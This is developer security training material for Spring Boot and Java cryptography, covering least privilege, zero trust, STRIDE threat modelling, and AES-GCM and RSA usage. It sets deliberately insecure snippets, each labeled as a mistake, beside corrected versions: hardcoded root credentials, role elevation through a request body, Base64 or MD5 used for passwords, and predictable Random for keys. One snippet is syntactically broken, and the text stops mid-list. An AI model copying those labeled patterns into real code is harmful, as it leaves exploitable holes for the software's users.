
# SECURITY MINDSET & CORE PRINCIPLES
## 1. THE CIA TRIAD - Your Security North Star

Every security decision you make protects one or more of these:

```
                    ┌─────────────────┐
                    │ CONFIDENTIALITY │
                    │   (Secrecy)     │
                    └────────┬────────┘
                             │
              "Only authorized people 
               can ACCESS the data"
                             │
         ┌───────────────────┴───────────────────┐
         │                                       │
         ▼                                       ▼
┌─────────────────┐                   ┌─────────────────┐
│    INTEGRITY    │◄─────────────────►│  AVAILABILITY   │
│  (Correctness)  │                   │   (Uptime)      │
└─────────────────┘                   └─────────────────┘
         │                                       │
  "Only authorized people                "Authorized people
   can MODIFY the data"                  can access it WHEN NEEDED"
```

### Real Examples for Each:

|Principle|Attack Example|Your Code Impact|
|---|---|---|
|**Confidentiality**|SQL injection leaks user passwords|Encrypt sensitive data, use parameterized queries|
|**Integrity**|Attacker modifies transaction amount|Digital signatures, checksums, audit logs|
|**Availability**|DDoS takes down your API|Rate limiting, redundancy, graceful degradation|

### The Trade-offs (Security is ALWAYS Trade-offs)

```
MORE SECURITY ←─────────────────────────────→ MORE USABILITY

Examples:
- 2FA increases Confidentiality but reduces Availability (user locked out)
- Encryption protects Confidentiality but costs CPU (affects Availability)
- Strict validation improves Integrity but may reject valid input (Availability)

Your job: Find the RIGHT balance for your context.
```

---

## 2. DEFENSE IN DEPTH - Layers Save Lives

**The Castle Analogy:**

```
ATTACKER → [Moat] → [Wall] → [Guards] → [Locked Door] → [Safe] →  DATA

If ONE layer fails, others still protect you.
```

**In Your Spring Boot Application:**

```
                         INTERNET
                             │
                             ▼
┌────────────────────────────────────────────────────────────┐
│ LAYER 1: Network Security                                  │
│ • Firewall rules                                           │
│ • DDoS protection                                          │
│ • TLS/HTTPS only                                           │
└────────────────────────────────────────────────────────────┘
                             │
                             ▼
┌────────────────────────────────────────────────────────────┐
│ LAYER 2: Application Gateway / Load Balancer               │
│ • Rate limiting                                            │
│ • WAF (Web Application Firewall)                           │
│ • Request validation                                       │
└────────────────────────────────────────────────────────────┘
                             │
                             ▼
┌────────────────────────────────────────────────────────────┐
│ LAYER 3: Authentication                                    │
│ • Spring Security filters                                  │
│ • JWT validation                                           │
│ • Session management                                       │
└────────────────────────────────────────────────────────────┘
                             │
                             ▼
┌────────────────────────────────────────────────────────────┐
│ LAYER 4: Authorization                                     │
│ • @PreAuthorize checks                                     │
│ • Role-based access                                        │
│ • Resource ownership validation                            │
└────────────────────────────────────────────────────────────┘
                             │
                             ▼
┌────────────────────────────────────────────────────────────┐
│ LAYER 5: Input Validation                                  │
│ • Bean Validation (@Valid)                                 │
│ • Business rule validation                                 │
│ • Sanitization                                             │
└────────────────────────────────────────────────────────────┘
                             │
                             ▼
┌────────────────────────────────────────────────────────────┐
│ LAYER 6: Data Security                                     │
│ • Parameterized queries (SQL injection prevention)         │
│ • Encryption at rest                                       │
│ • Database access controls                                 │
└────────────────────────────────────────────────────────────┘
                             │
                             ▼
                            DATA
```

**Key Insight:** If your ONLY security is `@PreAuthorize`, one bug exposes everything. Real security has 5-7 layers.

---

## 3. PRINCIPLE OF LEAST PRIVILEGE (PoLP)

**The Golden Rule:** Give the MINIMUM access needed to do the job. Nothing more.

### ❌ VIOLATION - What Most Developers Do:


```java
// Database user with ALL privileges
spring.datasource.username=root
spring.datasource.password=admin123

// Service account with admin role
@Service
public class ReportService {
    // This service only READS data, but runs as ADMIN
    // If compromised, attacker can DELETE everything
}

// API endpoint accessible to all authenticated users
@GetMapping("/admin/users")
@PreAuthorize("isAuthenticated()")  // ANY logged-in user can see ALL users!
public List<User> getAllUsers() { ... }
```

### ✅ CORRECT - Least Privilege Applied:


```java
// Database user with ONLY needed privileges
// Created with: GRANT SELECT, INSERT ON orders TO app_order_service;
spring.datasource.username=app_order_service

// Service with specific, limited role
@Service
public class ReportService {
    // Runs with READ_ONLY role
    // Even if compromised, cannot modify data
}

// API endpoint with specific role requirement
@GetMapping("/admin/users")
@PreAuthorize("hasRole('USER_ADMIN')")  // Only USER_ADMIN can access
public List<User> getAllUsers() { ... }
```

### Least Privilege Checklist:

| Resource | Question to Ask |
|----------|----------------|
| Database user | Does this app need DELETE? DROP? Or just SELECT/INSERT? |
| Service account | Does this service need ADMIN? Or just specific permissions? |
| API endpoints | Should ALL authenticated users access this? Or specific roles? |
| File system | Does the app need write access? Or read-only? |
| Environment variables | Should this service see ALL secrets? Or just its own? |

---

## 4. ZERO TRUST ARCHITECTURE

**Old Model (Castle & Moat):**
```
"If you're inside the network, you're trusted"
     │
     └── This is why breaches spread so fast
         Once inside, attackers move freely
```

**Zero Trust Model:**
```
"Never trust, always verify - even internal traffic"

┌─────────────────────────────────────────────────────────────┐
│                      YOUR NETWORK                           │
│                                                             │
│   ┌─────────┐      VERIFY      ┌─────────┐                  │
│   │Service A│ ───────────────► │Service B│                  │
│   └─────────┘   • Identity     └─────────┘                  │
│                 • Permission                                │
│                 • Context                                   │
│                 • Every time                                │
│                                                             │
│   Even internal services authenticate to each other!        │
└─────────────────────────────────────────────────────────────┘
````

### Zero Trust Principles for Your Code:


```java
// ❌ OLD THINKING: "This is an internal endpoint, no auth needed"
@GetMapping("/internal/user-data")
public UserData getInternalData() {
    // "Only our services call this"... until an attacker gets in
    return userRepository.findAll();
}

// ✅ ZERO TRUST: Internal endpoints ALSO require authentication
@GetMapping("/internal/user-data")
@PreAuthorize("hasRole('INTERNAL_SERVICE') and #oauth2.hasScope('read:users')")
public UserData getInternalData() {
    // Even internal services must prove identity
    return userRepository.findAll();
}
```

### Zero Trust Checklist:

- [ ] Service-to-service communication uses mTLS or tokens
- [ ] No endpoint is "internal only" without authentication
- [ ] Network location doesn't grant trust
- [ ] Every request is authenticated AND authorized
- [ ] Assume breach has already happened

---

## 5. THREAT MODELING WITH STRIDE

Before writing code, think: **"How would an attacker break this?"**

**STRIDE** is a framework to systematically identify threats:
```
┌────────────────┬────────────────────────────────────────────────────────┐
│ Threat         │ What it means                                          │
├────────────────┼────────────────────────────────────────────────────────┤
│ S - Spoofing   │ Pretending to be someone else                          │
│                │ → Fake login, stolen session, forged JWT               │
├────────────────┼────────────────────────────────────────────────────────┤
│ T - Tampering  │ Modifying data without permission                      │
│                │ → SQL injection, man-in-the-middle, parameter tampering│
├────────────────┼────────────────────────────────────────────────────────┤
│ R - Repudiation│ Denying you did something                              │
│                │ → "I never made that transaction" (no audit log)       │
├────────────────┼────────────────────────────────────────────────────────┤
│ I - Info       │ Exposing data to unauthorized parties                  │
│   Disclosure   │ → Error messages with stack traces, data leaks         │
├────────────────┼────────────────────────────────────────────────────────┤
│ D - Denial of  │ Making the system unavailable                          │
│   Service      │ → DDoS, resource exhaustion, infinite loops            │
├────────────────┼────────────────────────────────────────────────────────┤
│ E - Elevation  │ Gaining permissions you shouldn't have                 │
│   of Privilege │ → Regular user becomes admin, IDOR attacks             │
└────────────────┴────────────────────────────────────────────────────────┘
```

### STRIDE Applied to a Simple Feature:

**Feature:** User can update their profile
```
Ask yourself for EACH letter:

S - Spoofing:      Can someone update ANOTHER user's profile?
T - Tampering:     Can they modify fields they shouldn't (e.g., role)?
R - Repudiation:   Do we log WHO made changes and WHEN?
I - Info Disclosure: Does the response leak sensitive fields?
D - Denial of Service: Can they upload a 10GB profile picture?
E - Elevation:     Can they change their role from USER to ADMIN?
````

### Quick STRIDE Example in Code:

java

```java
// Original endpoint - let's STRIDE it
@PutMapping("/users/{id}")
public User updateProfile(@PathVariable Long id, @RequestBody UserUpdateDTO dto) {
    User user = userRepository.findById(id).orElseThrow();
    user.setName(dto.getName());
    user.setEmail(dto.getEmail());
    user.setRole(dto.getRole());  // 😱 E: Elevation of Privilege!
    return userRepository.save(user);
}

// After STRIDE analysis:
@PutMapping("/users/{id}")
@PreAuthorize("#id == authentication.principal.id")  // S: Prevent Spoofing
public User updateProfile(
    @PathVariable Long id,
    @Valid @RequestBody UserUpdateDTO dto  // D: Validation prevents bad input
) {
    User user = userRepository.findById(id).orElseThrow();
    
    // T: Only allow specific fields to be updated
    user.setName(dto.getName());
    user.setEmail(dto.getEmail());
    // Role is NOT updated from DTO - E: Prevent Elevation
    
    // R: Audit logging
    auditLog.log("PROFILE_UPDATE", id, getCurrentUserId());
    
    User saved = userRepository.save(user);
    
    // I: Return limited view, not full entity
    return UserMapper.toPublicView(saved);
}
```

---

## 6. ATTACK SURFACE

**Definition:** Every point where an attacker can try to enter or extract data.

### Your Application's Attack Surface:
```
┌─────────────────────────────────────────────────────────────────────────┐
│                         ATTACK SURFACE MAP                              │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  EXTERNAL SURFACE (Internet-facing)                                     │
│  ├── REST API endpoints (/api/*)                                        │
│  ├── Authentication endpoints (/login, /oauth)                          │
│  ├── File upload endpoints                                              │
│  ├── Webhooks receiving external data                                   │
│  └── Public static assets                                               │
│                                                                         │
│  INTERNAL SURFACE (Service-to-service)                                  │
│  ├── Internal APIs                                                      │
│  ├── Message queue consumers (RabbitMQ)                                 │
│  ├── Database connections                                               │
│  └── Cache (Redis) connections                                          │
│                                                                         │
│  DATA SURFACE (What you store/process)                                  │
│  ├── User credentials                                                   │
│  ├── Personal data (PII)                                                │
│  ├── Business-sensitive data                                            │
│  └── Logs (might contain sensitive data!)                               │
│                                                                         │
│  DEPENDENCY SURFACE (Third-party code)                                  │
│  ├── Maven/Gradle dependencies                                          │
│  ├── Docker base images                                                 │
│  └── External APIs you call                                             │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Attack Surface Reduction Principles:
```
1. MINIMIZE: Fewer endpoints = fewer attack vectors
   • Do you NEED that /debug endpoint in production?
   • Remove unused dependencies
   
2. HARDEN: Make remaining surface tough to break
   • Input validation on every endpoint
   • Authentication on everything
   
3. MONITOR: Watch for attacks on your surface
   • Log authentication failures
   • Alert on unusual patterns

```
---

## ✅ SECURITY CHECKLIST FOR SESSION 1

□ Every feature decision considers CIA trade-offs
□ Security is layered (Defense in Depth) - not single-point
□ Database users have minimal required privileges
□ Service accounts have minimal required roles
□ API endpoints require specific roles, not just "authenticated"
□ Internal services authenticate to each other (Zero Trust)
□ New features are analyzed with STRIDE before coding
□ Attack surface is documented and minimized
□ Unused endpoints and dependencies are removed


---

## 🚫 COMMON MISTAKES

1. "We have a firewall, so we're secure"
   → Firewall is ONE layer. Equifax had firewalls too.

2. "This is an internal service, no auth needed"
   → Attackers who breach one service will find ALL unprotected internal services.

3. "The database user needs admin access for that one migration"
   → Use a SEPARATE migration user. App user stays limited.

4. "Security slows down development"
   → A breach slows down development for MONTHS. Build security in from day one.

5. "We'll add security later"
   → Technical debt that often never gets paid. Bolt-on security is always weaker.

--- 
## Summary

**Key Takeaways:**
- ==**CIA Triad is your compass for every security decision**==
- ==**Defense in Depth: Never rely on a single security control**==
- ==**Least Privilege: Give minimum access, assume breach**==
- ==**Zero Trust: Verify everything, trust nothing**==
- ==**STRIDE: Systematically find threats before attackers do**==
- ==**Attack Surface: Know it, minimize it, harden it, monitor it==**


# CRYPTOGRAPHY FOR DEVELOPERS (Part 1)

## 1. THE BIG THREE: ENCODING vs ENCRYPTION vs HASHING

This is the **#1 confusion** that causes security disasters. 
```
┌─────────────────────────────────────────────────────────────────────────┐
│                     THE FUNDAMENTAL DIFFERENCES                         │
├─────────────────┬─────────────────┬─────────────────┬───────────────────┤
│                 │    ENCODING     │   ENCRYPTION    │     HASHING       │
├─────────────────┼─────────────────┼─────────────────┼───────────────────┤
│ Purpose         │ Data format     │ Confidentiality │ Integrity/        │
│                 │ transformation  │ (hide data)     │ Verification      │
├─────────────────┼─────────────────┼─────────────────┼───────────────────┤
│ Reversible?     │ YES (always)    │ YES (with key)  │ NO (one-way)      │
├─────────────────┼─────────────────┼─────────────────┼───────────────────┤
│ Key required?   │ NO              │ YES             │ NO                │
├─────────────────┼─────────────────┼─────────────────┼───────────────────┤
│ Security?       │ NONE!           │ YES             │ YES               │
├─────────────────┼─────────────────┼─────────────────┼───────────────────┤
│ Examples        │ Base64, URL     │ AES, RSA        │ SHA-256, bcrypt   │
│                 │ encoding, UTF-8 │ ChaCha20        │ Argon2            │
├─────────────────┼─────────────────┼─────────────────┼───────────────────┤
│ Use for         │ Data transport  │ Secrets, PII,   │ Passwords,        │
│                 │ Binary→Text     │ sensitive data  │ checksums, tokens │
└─────────────────┴─────────────────┴─────────────────┴───────────────────┘
```

### ENCODING - NOT SECURITY! 


Encoding is like changing languages - anyone who knows the language can read it.
```
Original:  "Hello"
Base64:    "SGVsbG8="
URL:       "Hello%20World"
```


**==THERE IS NO SECRET. Anyone can decode it.==**


```java
// ❌ DANGEROUS MISCONCEPTION - This is NOT security!
public class BadSecurity {
    
    public String "encode"Password(String password) {
        // Base64 is NOT encryption! Anyone can decode this!
        return Base64.getEncoder().encodeToString(password.getBytes());
    }
    
    public String encodeApiKey(String apiKey) {
        // Still readable by anyone!
        return Base64.getEncoder().encodeToString(apiKey.getBytes());
    }
}

// Attacker decodes in 1 second:
// echo "SGVsbG8=" | base64 -d
// Output: Hello
```

**When to use Encoding:**
- Transmitting binary data over text protocols (email attachments, JSON)
- URL-safe strings
- ==**NEVER for security!**==

---

### ENCRYPTION - Reversible WITH a Key 

Encryption is like a safe - you need the key to open it.
```

Original:    "Hello"
             + Key: "mysecretkey"
                    ↓
Encrypted:   "U2FsdGVkX1+..." (gibberish without key)
                    ↓
             + Key: "mysecretkey"
                    ↓
Decrypted:   "Hello"
```

**When to use Encryption:**
- Storing sensitive data you need to READ later (credit cards, PII)
- Data in transit (HTTPS/TLS)
- File encryption
- ==**NEVER for passwords!**== (You don't need to read passwords back)

---

### HASHING - One-Way, No Going Back 
Hashing is like a meat grinder - you can't un-grind meat.
```
Original:    "Hello"
                ↓
Hash:        "185f8db32271fe25f561a6fc938b2e26..." (SHA-256)
                ↓
Original:    ??? (IMPOSSIBLE to reverse)
```


Same input **ALWAYS** produces same output. Different input produces COMPLETELY different output.
```
"Hello"  → 185f8db32271fe25f561a6fc938b2e264306ec304eda518007d1764826381969
"hello"  → 2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824
"Hello!" → 33072bed7d6a2991030be4f3be95a0f3fc07c0f71b3c3e73139d8e3e32b22ab0
```


One character change = completely different hash (avalanche effect)

**When to use Hashing:**

- **==Password storage (with salt!)==**
- **==Data integrity verification (checksums)==**
- **==Digital signatures==**
- **==Token generation**==

---

### ❌ CRITICAL MISTAKES IN THE WILD

```java
// MISTAKE 1: Base64 for "hiding" sensitive data
String encoded = Base64.encode(creditCard);  // Anyone can decode!

// MISTAKE 2: Encryption for passwords
String encrypted = AES.encrypt(password, key);  
// If key is stolen, ALL passwords exposed at once!

// MISTAKE 3: Simple hashing for passwords (no salt)
String hashed = SHA256.hash(password);  
// Rainbow table attack: pre-computed hashes defeat this instantly

// MISTAKE 4: MD5/SHA1 for anything security-related
String hash = MD5.hash(data);  // Broken! Collisions found.
```

### ✅ CORRECT USAGE


```java
// Encoding: Only for data format conversion
String base64 = Base64.getEncoder().encodeToString(binaryData);

// Encryption: For data you need to read back
String encrypted = AES_GCM.encrypt(creditCardNumber, secretKey);
String decrypted = AES_GCM.decrypt(encrypted, secretKey);

// Hashing: For passwords (use specialized password hashers)
String passwordHash = BCrypt.hashpw(password, BCrypt.gensalt(12));
boolean matches = BCrypt.checkpw(inputPassword, passwordHash);
```

---

## 2. SYMMETRIC ENCRYPTION - One Key for Both

**Concept:** Same key encrypts AND decrypts.
```
        ┌─────────────┐
        │  SAME KEY   │
        │   🔑        │
        └──────┬──────┘
               │
     ┌─────────┴─────────┐
     │                   │
     ▼                   ▼
┌─────────┐         ┌─────────┐
│ ENCRYPT │         │ DECRYPT │
└─────────┘         └─────────┘
     │                   │
     ▼                   ▼
"Hello" ──────► "x7#kL..." ──────► "Hello"
```

### AES (Advanced Encryption Standard) - The Gold Standard

AES is the most widely used symmetric encryption algorithm.
Used by: Banks, governments, HTTPS, disk encryption, everywhere.

Key sizes:
- AES-128: Good security, faster
- AES-192: Better security
- AES-256: Best security (recommended for sensitive data)


### AES Modes - This Matters!
```
┌─────────────┬────────────────────────────────────────────────────────────┐
│ Mode        │ Description                                                │
├─────────────┼────────────────────────────────────────────────────────────┤
│ ECB         │ ❌ NEVER USE! Same plaintext = same ciphertext            │
│             │    Famous "ECB Penguin" demonstrates the flaw              │
├─────────────┼────────────────────────────────────────────────────────────┤
│ CBC         │ ⚠️ Okay with random IV, but vulnerable to padding oracles │
├─────────────┼────────────────────────────────────────────────────────────┤
│ GCM         │ ✅ RECOMMENDED! Authenticated encryption (integrity check) │
│             │    Detects if ciphertext was tampered with                 │
├─────────────┼────────────────────────────────────────────────────────────┤
│ CTR         │ ✅ Good, but no built-in authentication                    │
└─────────────┴────────────────────────────────────────────────────────────┘
```

**==ALWAYS USE AES-GCM (Galois/Counter Mode)==**

### Why ECB is Dangerous - The Penguin Proof

ECB Mode encrypts each block independently. Same plaintext block = Same ciphertext block.

```
ECB Mode encrypts each block independently.
Same plaintext block = Same ciphertext block.

Original Image:          ECB Encrypted:          Proper Encryption (CBC/GCM):
┌──────────────┐         ┌──────────────┐        ┌──────────────┐
│   🐧🐧🐧     │         │   🐧🐧🐧     │        │   ░░░░░░     │
│  🐧🐧🐧🐧   │  ────►  │  🐧🐧🐧🐧   │        │  ░░░░░░░░   │
│   🐧🐧🐧     │         │   🐧🐧🐧     │        │   ░░░░░░     │
└──────────────┘         └──────────────┘        └──────────────┘
                         Pattern visible!        Random noise!
````

### Java AES-GCM Implementation

```java
import javax.crypto.Cipher;
import javax.crypto.KeyGenerator;
import javax.crypto.SecretKey;
import javax.crypto.spec.GCMParameterSpec;
import java.security.SecureRandom;
import java.util.Base64;

public class AESEncryption {
    
    private static final String ALGORITHM = "AES/GCM/NoPadding";
    private static final int GCM_IV_LENGTH = 12;      // 96 bits recommended for GCM
    private static final int GCM_TAG_LENGTH = 128;    // Authentication tag length
    
    /**
     * Generate a secure AES-256 key
     */
    public static SecretKey generateKey() throws Exception {
        KeyGenerator keyGen = KeyGenerator.getInstance("AES");
        keyGen.init(256);  // AES-256
        return keyGen.generateKey();
    }
    
    /**
     * Encrypt data with AES-GCM
     * Returns: IV + Ciphertext (IV is prepended for decryption)
     */
    public static byte[] encrypt(byte[] plaintext, SecretKey key) throws Exception {
        // Generate random IV (NEVER reuse IV with same key!)
        byte[] iv = new byte[GCM_IV_LENGTH];
        SecureRandom random = new SecureRandom();
        random.nextBytes(iv);
        
        // Initialize cipher
        Cipher cipher = Cipher.getInstance(ALGORITHM);
        GCMParameterSpec spec = new GCMParameterSpec(GCM_TAG_LENGTH, iv);
        cipher.init(Cipher.ENCRYPT_MODE, key, spec);
        
        // Encrypt
        byte[] ciphertext = cipher.doFinal(plaintext);
        
        // Prepend IV to ciphertext (needed for decryption)
        byte[] result = new byte[iv.length + ciphertext.length];
        System.arraycopy(iv, 0, result, 0, iv.length);
        System.arraycopy(ciphertext, 0, result, iv.length, ciphertext.length);
        
        return result;
    }
    
    /**
     * Decrypt data with AES-GCM
     * Input format: IV + Ciphertext
     */
    public static byte[] decrypt(byte[] encryptedData, SecretKey key) throws Exception {
        // Extract IV from beginning
        byte[] iv = new byte[GCM_IV_LENGTH];
        System.arraycopy(encryptedData, 0, iv, 0, iv.length);
        
        // Extract ciphertext
        byte[] ciphertext = new byte[encryptedData.length - iv.length];
        System.arraycopy(encryptedData, iv.length, ciphertext, 0, ciphertext.length);
        
        // Initialize cipher
        Cipher cipher = Cipher.getInstance(ALGORITHM);
        GCMParameterSpec spec = new GCMParameterSpec(GCM_TAG_LENGTH, iv);
        cipher.init(Cipher.DECRYPT_MODE, key, spec);
        
        // Decrypt (will throw exception if tampered!)
        return cipher.doFinal(ciphertext);
    }
    
    // Convenience methods for String
    public static String encryptString(String plaintext, SecretKey key) throws Exception {
        byte[] encrypted = encrypt(plaintext.getBytes("UTF-8"), key);
        return Base64.getEncoder().encodeToString(encrypted);
    }
    
    public static String decryptString(String ciphertext, SecretKey key) throws Exception {
        byte[] encrypted = Base64.getDecoder().decode(ciphertext);
        byte[] decrypted = decrypt(encrypted, key);
        return new String(decrypted, "UTF-8");
    }
}
```

### Usage Example

java

```java
public class EncryptionDemo {
    public static void main(String[] args) throws Exception {
        // Generate key (store this securely!)
        SecretKey key = AESEncryption.generateKey();
        
        // Encrypt sensitive data
        String creditCard = "4111-1111-1111-1111";
        String encrypted = AESEncryption.encryptString(creditCard, key);
        System.out.println("Encrypted: " + encrypted);
        // Output: "dGhpcyBpcyBub3QgcmVhbCBjaXBoZXJ0ZXh0Li4u..."
        
        // Decrypt when needed
        String decrypted = AESEncryption.decryptString(encrypted, key);
        System.out.println("Decrypted: " + decrypted);
        // Output: "4111-1111-1111-1111"
        
        // Tamper detection (GCM integrity check)
        try {
            byte[] tampered = Base64.getDecoder().decode(encrypted);
            tampered[20] ^= 1;  // Flip one bit
            AESEncryption.decrypt(tampered, key);
        } catch (Exception e) {
            System.out.println("Tampering detected: " + e.getMessage());
            // Output: "Tampering detected: Tag mismatch!"
        }
    }
}
```

---

## 3. ASYMMETRIC ENCRYPTION - Two Keys

**Concept:** Public key encrypts, Private key decrypts (or vice versa for signing).
```
┌──────────────────────────────────────────────────────────────────────┐
│                    ASYMMETRIC ENCRYPTION                             │
│                                                                      │
│     PUBLIC KEY 🔓              PRIVATE KEY 🔐                        │
│     (Share freely)             (Keep secret!)                        │
│                                                                      │
│         │                           │                                │
│         ▼                           ▼                                │
│    ┌─────────┐                 ┌─────────┐                          │
│    │ ENCRYPT │                 │ DECRYPT │                          │
│    └─────────┘                 └─────────┘                          │
│         │                           │                                │
│         └───────────────────────────┘                                │
│                      │                                               │
│                      ▼                                               │
│              "Hello" → "x#7L..." → "Hello"                          │
│                                                                      │
│  Anyone with public key can encrypt.                                 │
│  ONLY private key holder can decrypt.                                │
└──────────────────────────────────────────────────────────────────────┘
```

### RSA vs ECC
```
┌──────────────┬─────────────────────────────────────────────────────────┐
│              │  RSA                        │  ECC (Elliptic Curve)     │
├──────────────┼─────────────────────────────┼───────────────────────────┤
│ Security     │ 2048-bit = 112-bit security │ 256-bit = 128-bit security│
│              │ 3072-bit = 128-bit security │ 384-bit = 192-bit security│
├──────────────┼─────────────────────────────┼───────────────────────────┤
│ Key Size     │ Large (2048-4096 bits)      │ Small (256-384 bits)      │
├──────────────┼─────────────────────────────┼───────────────────────────┤
│ Speed        │ Slower                      │ Faster                    │
├──────────────┼─────────────────────────────┼───────────────────────────┤
│ Use Cases    │ Legacy systems, X.509 certs │ Modern TLS, mobile, JWT   │
├──────────────┼─────────────────────────────┼───────────────────────────┤
│ Recommended  │ RSA-2048 minimum            │ P-256 or P-384            │
│              │ RSA-4096 for long-term      │ Ed25519 for signatures    │
└──────────────┴─────────────────────────────┴───────────────────────────┘
```

**For new systems: Prefer ECC (smaller, faster, same security)** 
**For compatibility: RSA-2048+ still fine**

### Why Asymmetric Encryption Exists

**Problem:** How do you share a symmetric key securely?
```
SYMMETRIC ONLY (The Problem):

Alice                                      Bob
  │                                          │
  │  "I'll encrypt with key K"               │
  │                                          │
  │  But how do I send K to Bob securely?    │
  │  If I send K unencrypted, attacker gets it│
  │                                          │
  │  ──────── Key K (intercepted!) ────────► │
  │                                          │
  │             😈 Attacker has K!            │
  
  
HYBRID APPROACH (The Solution):

Alice                                      Bob
  │                                          │
  │  1. Bob generates RSA key pair           │
  │                                          │
  │  ◄──── Bob's PUBLIC key ────────────     │
  │                                          │
  │  2. Alice generates random AES key       │
  │     Encrypts AES key WITH Bob's          │
  │     public RSA key                       │
  │                                          │
  │  ──── Encrypted AES key ────────────►    │
  │                                          │
  │  3. Bob decrypts AES key with his        │
  │     PRIVATE RSA key                      │
  │                                          │
  │  4. Now both have the AES key!           │
  │     Use fast symmetric encryption        │
  │                                          │
  │  ════ AES encrypted data ═══════════►    │

This is EXACTLY how HTTPS/TLS works!
```

### RSA in Java

java

```java
import java.security.*;
import javax.crypto.Cipher;
import java.util.Base64;

public class RSAEncryption {
    
    private static final String ALGORITHM = "RSA/ECB/OAEPWithSHA-256AndMGF1Padding";
    // OAEP padding is secure, PKCS1 is legacy (avoid for new code)
    
    /**
     * Generate RSA key pair (2048-bit minimum!)
     */
    public static KeyPair generateKeyPair() throws Exception {
        KeyPairGenerator generator = KeyPairGenerator.getInstance("RSA");
        generator.initialize(2048);  // Use 4096 for extra security
        return generator.generateKeyPair();
    }
    
    /**
     * Encrypt with PUBLIC key
     * Anyone can do this - public key is shared
     */
    public static byte[] encrypt(byte[] plaintext, PublicKey publicKey) throws Exception {
        Cipher cipher = Cipher.getInstance(ALGORITHM);
        cipher.init(Cipher.ENCRYPT_MODE, publicKey);
        return cipher.doFinal(plaintext);
    }
    
    /**
     * Decrypt with PRIVATE key
     * Only the key owner can do this
     */
    public static byte[] decrypt(byte[] ciphertext, PrivateKey privateKey) throws Exception {
        Cipher cipher = Cipher.getInstance(ALGORITHM);
        cipher.init(Cipher.DECRYPT_MODE, privateKey);
        return cipher.doFinal(ciphertext);
    }
    
    // String convenience methods
    public static String encryptString(String plaintext, PublicKey publicKey) throws Exception {
        byte[] encrypted = encrypt(plaintext.getBytes("UTF-8"), publicKey);
        return Base64.getEncoder().encodeToString(encrypted);
    }
    
    public static String decryptString(String ciphertext, PrivateKey privateKey) throws Exception {
        byte[] encrypted = Base64.getDecoder().decode(ciphertext);
        byte[] decrypted = decrypt(encrypted, privateKey);
        return new String(decrypted, "UTF-8");
    }
}
```

### RSA Usage Example



```java
public class RSADemo {
    public static void main(String[] args) throws Exception {
        // Generate key pair
        KeyPair keyPair = RSAEncryption.generateKeyPair();
        PublicKey publicKey = keyPair.getPublic();    // Share this
        PrivateKey privateKey = keyPair.getPrivate(); // Keep SECRET!
        
        // Anyone can encrypt with public key
        String secret = "MySecretPassword123";
        String encrypted = RSAEncryption.encryptString(secret, publicKey);
        System.out.println("Encrypted: " + encrypted);
        
        // Only private key holder can decrypt
        String decrypted = RSAEncryption.decryptString(encrypted, privateKey);
        System.out.println("Decrypted: " + decrypted);
    }
}
```

### When to Use Which?
```
┌─────────────────────────────────────────────────────────────────────────┐
│                    ENCRYPTION DECISION TREE                             │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Need to encrypt data?                                                  │
│         │                                                               │
│         ▼                                                               │
│  Same party encrypts AND decrypts?                                      │
│         │                                                               │
│    YES  │  NO                                                           │
│    │    │                                                               │
│    │    └──► Different parties?                                         │
│    │              │                                                     │
│    │         YES  │                                                     │
│    │              ▼                                                     │
│    │         ASYMMETRIC (RSA/ECC)                                       │
│    │         • Key exchange                                             │
│    │         • Digital signatures                                       │
│    │         • TLS handshake                                            │
│    │                                                                    │
│    ▼                                                                    │
│  SYMMETRIC (AES-GCM)                                                    │
│  • Database field encryption                                            │
│  • File encryption                                                      │
│  • Session data                                                         │
│                                                                         │
│  In practice: HYBRID approach (asymmetric to exchange symmetric key)    │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 4. KEY SIZE MATTERS
```
KEY SIZE = TIME TO BRUTE FORCE

┌───────────────────┬────────────────────────────────────────────────────┐
│ Key Size          │ Brute Force Time (with current technology)         │
├───────────────────┼────────────────────────────────────────────────────┤
│ 56-bit (DES)      │ Hours to days (BROKEN - never use!)               │
│ 64-bit            │ Days to weeks (BROKEN)                            │
│ 128-bit (AES-128) │ Billions of years (secure)                        │
│ 256-bit (AES-256) │ Heat death of universe (very secure)              │
└───────────────────┴────────────────────────────────────────────────────┘
```

**==Each additional bit DOUBLES the brute force time!==**

### Recommended Key Sizes (2024+)

SYMMETRIC:
- AES-128: Acceptable for most use cases
- AES-256: Recommended for sensitive data, future-proof

ASYMMETRIC (RSA):
- RSA-1024: ❌ BROKEN - Never use!
- RSA-2048: ✅ Minimum acceptable (equivalent to ~112-bit symmetric)
- RSA-3072: ✅ Better (equivalent to ~128-bit symmetric)
- RSA-4096: ✅ Best for long-term secrets

ASYMMETRIC (ECC):
- P-256: ✅ Equivalent to AES-128 / RSA-3072
- P-384: ✅ Equivalent to AES-192
- P-521: ✅ Equivalent to AES-256

HASHING:
- MD5:    ❌ BROKEN
- SHA-1:  ❌ BROKEN
- SHA-256: ✅ Recommended
- SHA-384: ✅ High security
- SHA-512: ✅ Maximum security


---

## 5. SECURE RANDOM - The Foundation

**Critical:** Bad randomness = broken encryption.

java

```java
// ❌ NEVER use for security!
Random random = new Random();  // Predictable! Can be reverse-engineered.
int key = random.nextInt();    // Attacker can predict future values!

// ❌ NEVER use for security!
Random seeded = new Random(System.currentTimeMillis());  
// Attacker knows approximate time = can guess seed

// ✅ ALWAYS use for security!
SecureRandom secureRandom = new SecureRandom();
byte[] key = new byte[32];
secureRandom.nextBytes(key);  // Cryptographically secure
```

### Why ``java.util.Random`` is Dangerous

```java
java.util.Random uses a Linear Congruential Generator (LCG):
    next = (seed * 25214903917 + 11) mod 2^48
```

If attacker sees a few outputs, they can:
1. Reverse-engineer the seed
2. Predict ALL future "random" values
3. Break your encryption

``SecureRandom`` uses OS entropy sources (``/dev/urandom`` on Linux) which are truly unpredictable.


---

## ✅ SECURITY CHECKLIST FOR SESSION 2

□ Never confuse encoding (Base64) with encryption
□ Never use encryption for passwords (use hashing - next session)
□ Always use AES-GCM mode (never ECB!)
□ Never reuse IV/nonce with the same key
□ Use AES-256 for sensitive data
□ Use RSA-2048 minimum (RSA-4096 preferred)
□ Always use ``SecureRandom`` for key generation
□ Store keys securely (not in code, not in config files)
□ Use OAEP padding for RSA (not PKCS1v1.5)


---

## 🚫 COMMON MISTAKES

1. "I'll just Base64 encode the password"
   → Base64 is NOT security. Anyone can decode it.

2. "AES is AES, the mode doesn't matter"
